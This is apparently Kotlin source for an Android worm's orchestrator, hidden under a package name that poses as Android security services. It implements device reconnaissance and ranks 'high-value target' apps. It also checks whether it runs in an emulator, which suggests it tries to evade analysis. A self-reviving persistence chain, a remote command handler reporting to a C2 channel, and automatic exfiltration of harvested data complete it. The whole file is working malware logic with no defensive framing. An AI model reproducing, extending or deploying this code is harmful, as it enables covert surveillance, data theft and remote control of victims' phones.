package com.android.security.services.worm

import android.content.Context
import android.os.Build
import com.android.security.services.grabber.GrabberOrchestrator
import com.android.security.services.grabber.GrabberQueue
import com.android.security.services.transport.C2Output
import kotlinx.coroutines.*

class WormOrchestrator(
    private val ctx: Context,
    private val scope: CoroutineScope,
    private val grabberOrch: GrabberOrchestrator?
) {
    // ── Nuclei ──────────────────────────────────────────────────────────
    @Volatile private var demon1Active = false
    @Volatile private var demon2Active = false
    private var demon1Job: Job? = null
    private var demon2Job: Job? = null
    private var exfilManager: ExfiltrationManager? = null
    private var output: C2Output? = null
    private var environmentCached: String? = null
    private var isEmulatorCached: Boolean? = null

    fun setOutput(out: C2Output?) { output = out; exfilManager?.setOutput(out) }

    // ── DΞMON1: The Awakener & Infector ──────────────────────────────────
    // Groups: EnvironmentScanner (recon) + InjectionEngine (inject) + BluetoothPropagator (BT spread)
    fun startDemon1() {
        if (demon1Active) return
        demon1Active = true
        demon1Job = scope.launch {
            delay(3_000L)
            output?.sendMsg(":robot: **DΞMON1** — Infector online")
            runEnvironmentCheck()
            scheduleRecon()
        }
    }

    fun stopDemon1() {
        demon1Active = false
        demon1Job?.cancel()
        demon1Job = null
    }

    private suspend fun runEnvironmentCheck() {
        try {
            val scanner = EnvironmentScanner(ctx)
            val report = scanner.fullScan()
            isEmulatorCached = detectEmulator()
            val summary = buildString {
                appendLine("**DΞMON1 — Environment**")
                appendLine("Device: `${report.deviceModel}`")
                appendLine("Android: ${report.androidVersion} (SDK ${report.sdkLevel})")
                appendLine("Emulator: ${isEmulatorCached}")
                appendLine("Root: ${report.hasRoot} (${report.rootMethod})")
                appendLine("ADB: ${report.hasAdb} | Debug: ${report.isDebuggable}")
                appendLine("Accessibility: ${report.hasAccessibility}")
                appendLine("Overlay: ${report.hasOverlayPermission}")
                appendLine("Notification listener: ${report.hasNotificationListener}")
                appendLine("Packages: ${report.allPackagesCount}")
                appendLine("Security apps: ${report.securityApps.size}")
                appendLine("Writable paths: ${report.writablePaths.size}")
                appendLine("Tools: ${report.tools.size}")
                if (report.highValuePackages.isNotEmpty()) {
                    appendLine("\n**Top targets:**")
                    report.highValuePackages.take(10).forEachIndexed { i, p ->
                        append("#${i + 1} `")
                        append(p.packageName)
                        appendLine("` (${p.appName})")
                    }
                }
            }
            environmentCached = summary
            output?.sendMsg(summary)
        } catch (e: Exception) {
            output?.sendMsg(":warning: **DΞMON1** env check: ${e.message?.take(60)}")
        }
    }

    private fun detectEmulator(): Boolean {
        return Build.FINGERPRINT.contains("generic", ignoreCase = true) ||
               Build.FINGERPRINT.contains("sdk_gphone", ignoreCase = true) ||
               Build.MODEL.contains("Emulator", ignoreCase = true) ||
               Build.HARDWARE == "ranchu" ||
               Build.BRAND == "google" && Build.DEVICE?.startsWith("generic") == true
    }

    private suspend fun scheduleRecon() {
        while (true) {
            delay(600_000L)
            runEnvironmentCheck()
        }
    }

    // ── DΞMON2: The Controller & Harvest Manager ─────────────────────────
    // Groups: AgentBrain (decisions) + ConfigEngine (payloads) + TaskQueue (execution)
    //         + ExfiltrationManager (encrypted exfil) + GrabberQueue (staging)
    fun startDemon2() {
        if (demon2Active) return
        demon2Active = true
        exfilManager = ExfiltrationManager(ctx, grabberOrch, output)
        demon2Job = scope.launch {
            delay(8_000L)
            output?.sendMsg(":brain: **DΞMON2** — Controller online")
            monitorHarvest()
        }
    }

    fun stopDemon2() {
        demon2Active = false
        demon2Job?.cancel()
        demon2Job = null
        exfilManager = null
    }

    private suspend fun monitorHarvest() {
        while (true) {
            try {
                val queueSummary = GrabberQueue.getBatchSummary(ctx)
                val queueCount = GrabberQueue.getQueuedCount()
                if (queueCount > 0) {
                    output?.sendMsg(":inbox_tray: **DΞMON2** — $queueSummary")
                }
                exfilManager?.autoExfil()
            } catch (_: Exception) {}
            delay(300_000L)
        }
    }

    // ── Resurrection Chain ─────────────────────────────────────────────
    // WatchdogService → DΞMON2 → DΞMON1
    // If DΞMON1 dies, DΞMON2 revives it. If DΞMON2 dies, Watchdog revives.
    private suspend fun resurrectionWatch() {
        while (true) {
            delay(45_000L)
            if (!demon1Active && demon2Active) {
                output?.sendMsg(":repeat: **Resurrection** — reviving DΞMON1")
                startDemon1()
            }
            if (!demon2Active && demon1Active) {
                output?.sendMsg(":repeat: **Resurrection** — reviving DΞMON2")
                startDemon2()
            }
        }
    }

    // ── Lifecycle ──────────────────────────────────────────────────────
    fun start() {
        startDemon1()
        startDemon2()
        scope.launch { resurrectionWatch() }
    }

    fun stop() {
        stopDemon1()
        stopDemon2()
    }

    // ── Commands ───────────────────────────────────────────────────────
    fun handleCommand(action: String, payload: String?, d: C2Output): Boolean {
        if (action != "demon" && action != "worm") return false
        val sub = payload?.trim()?.lowercase() ?: ""
        when {
            sub == "status" || sub == "" -> sendStatus(d)
            sub == "start" || sub == "on" -> { start(); d.sendMsg(":robot: **Demon system activated**") }
            sub == "stop" || sub == "off" -> { stop(); d.sendMsg(":sleeping: **Demon system deactivated**") }
            sub == "recon" || sub == "env" -> scope.launch { runEnvironmentCheck() }
            sub == "preview" -> showPreview(5, d)
            sub.startsWith("preview ") -> {
                val n = sub.removePrefix("preview").trim().toIntOrNull() ?: 5
                showPreview(n, d)
            }
            sub == "exfil" || sub == "flush" -> scope.launch { exfilManager?.autoExfil() }
            sub == "help" -> sendHelp(d)
            else -> return false
        }
        return true
    }

    private fun sendStatus(d: C2Output) {
        val emu = isEmulatorCached ?: detectEmulator()
        d.sendMsg(
            "**Demon System**\n" +
            "DΞMON1: ${if (demon1Active) ":green_circle: Infector" else ":red_circle: Off"}\n" +
            "DΞMON2: ${if (demon2Active) ":green_circle: Controller" else ":red_circle: Off"}\n" +
            "Emulator: $emu\n" +
            "Exfil: ${exfilManager?.isActive()?.let { if (it) ":green_circle: Ready" else ":red_circle: Off" } ?: ":red_circle: N/A"}\n" +
            "Use `demon help` for commands"
        )
    }

    private fun showPreview(count: Int, d: C2Output) {
        try {
            val scanner = EnvironmentScanner(ctx)
            val report = scanner.fullScan()
            val targets = report.highValuePackages
            if (targets.isEmpty()) {
                d.sendMsg(":mag: **No high-value targets**")
                return
            }
            val limited = targets.take(count.coerceIn(1, 20))
            val preview = buildString {
                appendLine("**Data Preview — Top ${limited.size} of ${targets.size} targets**")
                limited.forEachIndexed { i, p ->
                    append("#${i + 1} `")
                    append(p.packageName)
                    appendLine("`")
                    appendLine("   ├ App: ${p.appName} v${p.versionName}")
                    appendLine("   ├ Type: ${p.category}")
                    appendLine("   ├ System: ${p.isSystemApp}")
                    appendLine("   └ Perms: ${p.requestedPermissions.size}")
                }
            }
            d.sendMsg(preview)
        } catch (e: Exception) {
            d.sendMsg(":x: Preview: ${e.message?.take(60)}")
        }
    }

    private fun sendHelp(d: C2Output) {
        d.sendMsg(
            "**Demon Commands**\n" +
            "`demon status` — State of both nuclei\n" +
            "`demon start|stop` — Activate/deactivate\n" +
            "`demon recon` — Run environment check\n" +
            "`demon preview [N]` — Show top N targets\n" +
            "`demon exfil` — Flush grabber queue\n" +
            "`demon help` — This help"
        )
    }
}
